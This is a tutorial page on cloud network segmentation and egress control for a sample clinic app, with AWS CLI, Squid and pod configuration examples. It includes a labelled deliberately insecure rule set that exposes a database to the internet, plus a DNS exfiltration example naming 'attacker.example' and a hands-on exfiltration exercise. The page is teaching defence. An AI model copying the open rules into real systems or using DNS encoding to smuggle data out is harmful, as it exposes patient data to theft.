---
title: Network segmentation and egress control
description: How VPCs, subnets, security groups, private endpoints and egress allow-lists keep ClinicLite's database off the internet and stop stolen data from leaving.
sidebar:
  order: 3
---

Identity controls decide who may call what. Network controls decide who can even reach what, and where your servers are allowed to send data. This page builds ClinicLite's cloud network from the inside out.

## Why it matters

A clinic building has a waiting room anyone can walk into, consulting rooms behind a reception desk, and a records room that only staff with a badge can enter. Nobody would put the records room door directly onto the street. And if a stranger tried to carry a filing cabinet out the back door, someone would notice.

[**Network segmentation**](/start-here/glossary/#network-segmentation) is the same idea for servers: split the network into zones, put only the front door on the internet, and control which zone may talk to which. It is [**defense in depth**](/start-here/glossary/#defense-in-depth). If an attacker finds a bug in the Next.js frontend, segmentation means they still cannot open a direct connection to Postgres.

The second half, often forgotten, is the back door. Most real attacks end with data leaving: an attacker who gets code running in a pod uploads a database dump to their own server. [**Egress control**](/start-here/glossary/#egress-control) (limiting outbound traffic) turns "they got in" into "they got in but could not get anything out".

## How it works

### VPCs and subnets

A [**VPC**](/start-here/glossary/#vpc) (virtual private cloud) is your own private network inside the cloud, with an IP range such as `10.20.0.0/16`. Google Cloud calls it a VPC network; Azure calls it a VNet. It is divided into [**subnets**](/start-here/glossary/#subnet), smaller ranges like `10.20.1.0/24`.

A public subnet has a route to an internet gateway, so things in it can have public IP addresses. A private subnet has no such route: nothing on the internet can start a connection to anything inside it. Outbound traffic from a private subnet goes through a [**NAT gateway**](/start-here/glossary/#nat-gateway), which lets servers start connections out but not receive new connections in.

```text
                               Internet
                                  |
                          +---------------+
                          | Internet GW   |
                          +-------+-------+
   VPC 10.20.0.0/16               |
  +-------------------------------+----------------------------------------+
  |  Public subnets 10.20.0.0/24  |                                        |
  |   +-----------------+   +-----+-----------+   +---------------------+  |
  |   | Load balancer   |   | NAT gateway     |   | Egress proxy /      |  |
  |   | (443 only)      |   |                 |<--| firewall allow-list |  |
  |   +--------+--------+   +-----------------+   +----------^----------+  |
  |------------|-------------------------------------------- |-------------|
  |  Private app subnets 10.20.1.0/24                        |             |
  |   +--------v-------------------------------+             |             |
  |   | EKS worker nodes: Next.js, FastAPI,    |-------------+             |
  |   | FHIR server, LLM worker                |   (all outbound traffic)  |
  |   +--------+-----------------------+-------+                           |
  |------------|-----------------------|-----------------------------------|
  |  Private data subnets 10.20.2.0/24 |                                   |
  |   +--------v--------+     +--------v---------+                         |
  |   | RDS Postgres    |     | VPC endpoints:   |--> S3, KMS, Secrets Mgr |
  |   | (5432, no IP)   |     | S3, KMS, STS     |    (never via internet) |
  |   +-----------------+     +------------------+                         |
  +------------------------------------------------------------------------+
```

### Security groups

A [**security group**](/start-here/glossary/#security-group) is a stateful firewall attached to a resource such as a VM, load balancer or database. Its rules say which sources may connect on which ports. Like IAM, it is default-deny for inbound traffic.

The powerful trick is that a rule's source can be *another security group* instead of an IP range. "Allow 5432 from the EKS node group" stays correct when nodes are replaced and their IPs change. Google Cloud uses firewall rules with network tags or service accounts; Azure uses network security groups. The idea is the same.

### Private endpoints

By default, when your pod calls S3 or KMS, the request goes out through the NAT gateway to the provider's public endpoint. A [**private endpoint**](/start-here/glossary/#private-endpoint) puts the service inside your VPC instead. On AWS these are VPC endpoints: gateway endpoints for S3 and DynamoDB, and interface endpoints (built on AWS PrivateLink) for most other services. Google Cloud has Private Service Connect and Private Google Access; Azure has Private Link.

Private endpoints help twice. Traffic to S3 never crosses the internet, and you can write a bucket policy that refuses any request that did not come through your endpoint (the `aws:SourceVpce` condition from [cloud IAM](/cloud/cloud-iam/)). A stolen credential used from an attacker's laptop then fails.

### Egress control

A NAT gateway lets *everything* out. That is convenient, and it is exactly what an attacker wants. Egress control puts a filter in the outbound path:

- An egress proxy (Squid, Envoy, or a managed one such as Google's Secure Web Proxy) that only forwards requests to allow-listed domains.
- A managed firewall with domain rules (AWS Network Firewall, Azure Firewall, Google Cloud NGFW) between the private subnets and the NAT gateway.
- Kubernetes [**NetworkPolicy**](/start-here/glossary/#networkpolicy) egress rules, so most pods cannot reach the internet at all. See [Kubernetes security](/cloud/kubernetes/).

ClinicLite's allow-list is short: its LLM provider's API, Clerk, its email provider, and the container registry. Everything else is blocked and logged.

### DNS exfiltration

There is one more door. Even with HTTP blocked, a compromised pod can usually still look up names through [**DNS**](/start-here/glossary/#dns). [**DNS exfiltration**](/start-here/glossary/#dns-exfiltration) hides stolen data inside lookups: a query for `cGF0aWVudDQ0.attacker.example` sends the encoded text to whoever runs the `attacker.example` nameserver. Each query carries little, but thousands of queries carry a database.

Defenses are a DNS firewall that only resolves allowed domains (Route 53 Resolver DNS Firewall, Cloud DNS response policies, Azure DNS security policy), and alerts on unusually long names or high query volume to one domain.

## A worked example

ClinicLite's first deployment put Postgres in a public subnet "so the team can connect from home".

:::caution[Vulnerable code]
This snippet is deliberately insecure so you can see the flaw. Do not copy it into a real app.
:::

```sh
# VULNERABLE: database reachable from the whole internet, all egress open
aws ec2 authorize-security-group-ingress \
  --group-id sg-0a1111111111111aa \
  --protocol tcp --port 5432 --cidr 0.0.0.0/0

aws ec2 authorize-security-group-egress \
  --group-id sg-0b2222222222222bb \
  --protocol -1 --cidr 0.0.0.0/0
```

Anyone on the internet can now try passwords against the database, and every pod can send anything anywhere. The fix moves the database into a private subnet, allows 5432 only from the EKS nodes' security group, adds an S3 endpoint, and routes outbound web traffic through the proxy.

```sh
# FIXED: database only reachable from the app tier
aws ec2 revoke-security-group-ingress \
  --group-id sg-0a1111111111111aa \
  --protocol tcp --port 5432 --cidr 0.0.0.0/0

aws ec2 authorize-security-group-ingress \
  --group-id sg-0a1111111111111aa \
  --protocol tcp --port 5432 \
  --source-group sg-0b2222222222222bb

# Nodes may only send traffic out to the proxy (3128), the database (5432)
# and HTTPS inside the VPC (the interface endpoints)
aws ec2 revoke-security-group-egress \
  --group-id sg-0b2222222222222bb \
  --protocol -1 --cidr 0.0.0.0/0
aws ec2 authorize-security-group-egress \
  --group-id sg-0b2222222222222bb \
  --protocol tcp --port 3128 --source-group sg-0e5555555555555ee
aws ec2 authorize-security-group-egress \
  --group-id sg-0b2222222222222bb \
  --protocol tcp --port 5432 --source-group sg-0a1111111111111aa
aws ec2 authorize-security-group-egress \
  --group-id sg-0b2222222222222bb \
  --protocol tcp --port 443 --cidr 10.20.0.0/16

# Private path to S3 for the private route table
aws ec2 create-vpc-endpoint \
  --vpc-id vpc-0c3333333333333cc \
  --service-name com.amazonaws.us-east-1.s3 \
  --vpc-endpoint-type Gateway \
  --route-table-ids rtb-0d444444444444dd
```

Developers who need the database use a bastion-free method such as AWS Systems Manager Session Manager port forwarding, which requires IAM sign-in with MFA instead of an open port.

Here `sg-0e5555555555555ee` is the egress proxy's security group. (Node-to-node and DNS rules for the cluster itself are left out to keep the example short; managed node groups add them for you.) The S3 gateway endpoint is reached through the route table, and gateway traffic is matched by the S3 prefix list, so in a real setup you also allow 443 to that prefix list.

The egress allow-list for the proxy is plain configuration. A Squid example:

```text
# /etc/squid/squid.conf (excerpt) -- FIXED: only these destinations
acl allowed_sites dstdomain .clerk.com api.llm-provider.example api.email-provider.example
acl SSL_ports port 443
http_access deny !SSL_ports
http_access allow allowed_sites
http_access deny all
```

Finally, the application must use the proxy. Most HTTP libraries in Python honour the standard environment variables, which you set in the pod spec:

```yaml
env:
  - name: HTTPS_PROXY
    value: "http://egress-proxy.internal.cliniclite:3128"
  - name: NO_PROXY
    value: "localhost,127.0.0.1,.svc,.cluster.local,169.254.169.254"
```

Proxy variables only help code that cooperates. The real enforcement is that the nodes' security group and NetworkPolicy block direct outbound traffic, so the proxy is the only way out.

## Common mistakes

- "Temporary" public databases. A 0.0.0.0/0 rule added for a demo is found by internet-wide scanners within hours. Use Session Manager, a VPN, or cloud-native identity-aware access instead.
- Rules based on IP ranges that drift. Hard-coded node IPs break or, worse, end up pointing at someone else's resource. Reference security groups or service accounts.
- Assuming private means safe. Segmentation slows attackers; it does not replace [**authentication**](/start-here/glossary/#authentication). The database still needs strong credentials and TLS inside the VPC.
- Leaving egress wide open. Without egress control, [**SSRF**](/start-here/glossary/#ssrf) bugs and compromised dependencies can reach anything, including attacker servers. Start by logging egress (VPC Flow Logs) so you know what to allow.
- Forgetting the metadata service. `169.254.169.254` hands out node credentials. Block it for pods that don't need it, and require IMDSv2 on AWS.
- Ignoring DNS. An HTTP allow-list with unrestricted DNS still leaks. Add a DNS firewall or at least DNS query logging.

## Try it yourself

1. In an AWS or Google Cloud account you own, create a VPC with one public and one private subnet. Launch a tiny VM in the private subnet with no public IP and confirm you cannot reach it from your laptop.
2. Turn on VPC Flow Logs for the private subnet for a day. Read which destinations your workloads actually talk to. That list is your first draft egress allow-list.
3. Locally, run Squid in Docker with the allow-list above. From a container on the same Docker network, `curl -x http://squid:3128 https://example.com` should fail, and an allowed domain should succeed.
4. On your own machine, run `tcpdump -i any port 53` while you `dig $(echo secret | base64).example.com`. Watch the "data" leave in the query name, which is DNS exfiltration in one line.

## Key terms

- [**Network segmentation**](/start-here/glossary/#network-segmentation): dividing a network into zones with controlled paths between them.
- [**VPC**](/start-here/glossary/#vpc): your private network inside a cloud provider.
- [**Subnet**](/start-here/glossary/#subnet): a smaller IP range inside a VPC; public or private.
- [**Security group**](/start-here/glossary/#security-group): a stateful firewall attached to a cloud resource.
- [**NAT gateway**](/start-here/glossary/#nat-gateway): lets private servers start outbound connections without being reachable inbound.
- [**Private endpoint**](/start-here/glossary/#private-endpoint): a cloud service reachable from inside your VPC without the internet.
- [**Egress control**](/start-here/glossary/#egress-control): restricting where your systems may send traffic.
- [**DNS exfiltration**](/start-here/glossary/#dns-exfiltration): smuggling data out inside DNS queries.

## Go deeper

- [Amazon VPC security best practices](https://docs.aws.amazon.com/vpc/latest/userguide/vpc-security-best-practices.html)
- [AWS PrivateLink and VPC endpoints](https://docs.aws.amazon.com/vpc/latest/privatelink/what-is-privatelink.html)
- [Google Cloud: VPC network overview](https://cloud.google.com/vpc/docs/vpc)
- [Azure Private Link overview](https://learn.microsoft.com/en-us/azure/private-link/private-link-overview)
- [MITRE ATT&CK T1048: exfiltration over alternative protocol](https://attack.mitre.org/techniques/T1048/)
- [NIST SP 800-207: zero trust architecture](https://csrc.nist.gov/pubs/sp/800/207/final)

Related pages: [networking basics](/systems/networking-basics/), [data leakage to LLM providers](/ai/data-leakage-llm/), [attack surface](/foundations/attack-surface/).
